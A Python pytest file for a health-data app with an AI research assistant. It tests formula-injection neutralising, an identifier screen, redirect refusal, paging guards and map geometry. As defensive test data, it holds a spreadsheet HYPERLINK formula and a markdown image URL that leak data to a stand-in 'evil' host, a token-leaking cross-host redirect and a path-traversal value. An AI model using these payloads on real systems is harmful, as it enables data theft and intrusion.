"""Input hardening and data-labelling rules: exports, identifier screen, HTTP client, paging, map shapes."""

from __future__ import annotations

import io

import httpx
import pandas as pd
import pytest
from openpyxl import load_workbook

from services.assistant import PrivacyGuardError, ResearchAssistant, check_question, strip_images
from services.exports import neutralize_formulas, to_csv_bytes, to_excel_bytes
from services.http import ApiClient, ApiError
from services.registry import hospital_measure_semantics
from services.sources import census, cms
from services.sources.base import PageGuard
from tests import fixtures as fx
from tests.conftest import FAST_HTTP
from tests.test_assistant_mimic import FakeClient, response, text_block, tool_block


class TestFormulaInjection:
    def test_column_names_that_start_a_formula_are_neutralized(self):
        assert list(neutralize_formulas(pd.DataFrame({"=1+1": ["a"], "State": ["GA"]})).columns) == ["'=1+1", "State"]

    def test_text_cells_that_start_a_formula_are_neutralized(self):
        frame = pd.DataFrame(
            {"sponsor": ['=HYPERLINK("http://evil/?x="&A2,"click")', "+1", "@SUM(A1)", "Emory"], "n": [1, -2, 3, 4]}
        )
        out = neutralize_formulas(frame)
        assert out["sponsor"].tolist()[:3] == ["'" + v for v in frame["sponsor"].tolist()[:3]]
        assert out["sponsor"].iloc[3] == "Emory" and out["n"].tolist() == [1, -2, 3, 4]  # numbers untouched
        assert b"'=HYPERLINK" in to_csv_bytes(frame)
        wb = load_workbook(io.BytesIO(to_excel_bytes({"data": frame}, [])))
        cell = wb["data"]["A2"]
        assert cell.data_type == "s" and str(cell.value).startswith("'=")


class TestIdentifierScreen:
    @pytest.mark.parametrize(
        "question",
        [
            "SSN 123456789 for this patient",
            "ssn 123 45 6789",
            "born 3/4/1980, diabetic?",
            "lives at 12 Elm Street with COPD",
            "member id 1234567890",
        ],
    )
    def test_blocks_more_identifier_shapes(self, question):
        with pytest.raises(PrivacyGuardError):
            check_question(question)

    @pytest.mark.parametrize(
        "question",
        [
            "How many babies are born preterm in Georgia?",
            "Diabetes prevalence among adults 65+ in 2023?",
            "Compare obesity in Fulton and DeKalb counties",
        ],
    )
    def test_allows_population_questions(self, question):
        assert check_question(question) == question

    def test_markdown_images_are_stripped(self):
        assert strip_images("See ![x](https://evil/?q=secret) and text") == "See [image removed] and text"


def test_tool_call_cap_limits_runaway_tool_use(loaded, engine):
    from services.assistant import MAX_TOOL_CALLS, AnalysisToolkit

    toolkit = AnalysisToolkit(engine, loaded.specs)
    many = [tool_block("list_available_measures", {}, f"t{i}") for i in range(MAX_TOOL_CALLS + 3)]
    client = FakeClient([response("tool_use", many), response("end_turn", [text_block("done")])])
    answer = ResearchAssistant(toolkit, client, model="m").ask("List measures")
    ok = [c for c in answer.tool_calls if c.ok]
    assert len(ok) == MAX_TOOL_CALLS and any("step limit" in (c.error or "") for c in answer.tool_calls)


def test_medicare_tool_reports_percentages_with_units(loaded, engine):
    from services.assistant import AnalysisToolkit

    out = AnalysisToolkit(engine, loaded.specs).execute("medicare_spending_summary", {"state": "GA", "year": 0})
    assert out["selected_year"][0]["readmission_rate"] == pytest.approx(16.0)  # fixture fraction 0.16 -> 16 %
    assert "percent" in out["units"]["readmission_rate"] and "nominal" in out["notes"]


class TestHttpHardening:
    @pytest.mark.parametrize("header", ["-5", "nan", "inf", "Wed, 21 Oct 2026 07:28:00 GMT"])
    def test_bad_retry_after_values_do_not_crash(self, header):
        sleeps = []
        responses = iter([httpx.Response(503, headers={"Retry-After": header}), httpx.Response(200, json={})])
        with ApiClient(
            FAST_HTTP, transport=httpx.MockTransport(lambda r: next(responses)), sleep=sleeps.append
        ) as client:
            client.get_json("https://api.example.gov/x")
        assert len(sleeps) == 1 and 0 <= sleeps[0] <= FAST_HTTP.backoff_max_seconds

    def test_same_host_redirect_followed_cross_host_refused(self):
        def handler(request):
            if request.url.path == "/old":
                return httpx.Response(301, headers={"Location": "/new"})
            if request.url.path == "/leak":
                return httpx.Response(302, headers={"Location": "https://evil.example.com/collect"})
            assert "X-App-Token" not in request.headers or request.url.host == "api.example.gov"
            return httpx.Response(200, json={"ok": True})

        with ApiClient(FAST_HTTP, transport=httpx.MockTransport(handler), sleep=lambda s: None) as client:
            assert client.get_json("https://api.example.gov/old", headers={"X-App-Token": "t"}).data == {"ok": True}
            with pytest.raises(ApiError, match="Refusing redirect"):
                client.get_json("https://api.example.gov/leak", headers={"X-App-Token": "t"})


def test_page_guard_stops_repeated_pages_and_runaway_paging():
    guard = PageGuard("https://x", max_pages=3)
    guard.check([{"a": 1}])
    with pytest.raises(ApiError, match="same page twice"):
        guard.check([{"a": 1}])
    guard = PageGuard("https://x", max_pages=2)
    guard.check([{"a": 1}])
    guard.check([{"a": 2}])
    with pytest.raises(ApiError, match="exceeded"):
        guard.check([{"a": 3}])


def test_county_polygons_are_rewound_clockwise_for_plotly():
    fc = census.validate_feature_collection(fx.county_geojson("13"), "13")
    ring = fc["features"][0]["geometry"]["coordinates"][0]
    assert census._signed_area(ring) < 0  # exterior ring clockwise (d3-geo convention)
    multi = census.rewind_for_d3({"type": "MultiPolygon", "coordinates": [[[[0, 0], [1, 0], [1, 1], [0, 0]]]]})
    assert census._signed_area(multi["coordinates"][0][0]) < 0
    with pytest.raises(ValueError):
        census.load_or_fetch_county_geojson(None, "https://x", __import__("pathlib").Path("."), "../../etc")  # type: ignore[arg-type]


def test_measure_semantics_cover_loaded_measures():
    assert "%" in hospital_measure_semantics("MORT_30_HF")["unit"]
    assert "per 1,000" in hospital_measure_semantics("PSI_03")["unit"]
    assert "composite" in hospital_measure_semantics("PSI_90")["unit"]
    assert "per 100 discharges" in hospital_measure_semantics("EDAC_30_HF")["unit"]
    assert "national median" in hospital_measure_semantics("MSPB-1")["unit"]
    assert hospital_measure_semantics("UNKNOWN")["unit"] == "see CMS data dictionary"
    assert "lower" in hospital_measure_semantics("READM_30_HF")["direction"]


def test_geo_variation_rejects_age_stratified_rows():
    rows = fx.gv_records()[:3]
    rows.append({**rows[1], "BENE_AGE_LVL": "<65"})
    df, report = cms.parse_geo_variation(rows)
    assert len(df) == 3 and any("age-stratified" in n for n in report.issues)
    assert "age_level" not in df.columns


class TestMeasureLabels:
    def test_access2_short_name_says_what_the_measure_counts(self):
        from data.repository import _clarify_short_names

        frame = pd.DataFrame({"measure_id": ["ACCESS2", "DIABETES"], "short_name": ["Health Insurance", "Diabetes"]})
        out = _clarify_short_names(frame)
        assert out["short_name"].tolist() == ["No health insurance (ages 18-64)", "Diabetes"]
        assert frame["short_name"].iloc[0] == "Health Insurance"  # input not mutated

    def test_clarify_tolerates_frames_without_labels(self):
        from data.repository import _clarify_short_names

        assert _clarify_short_names(pd.DataFrame()).empty
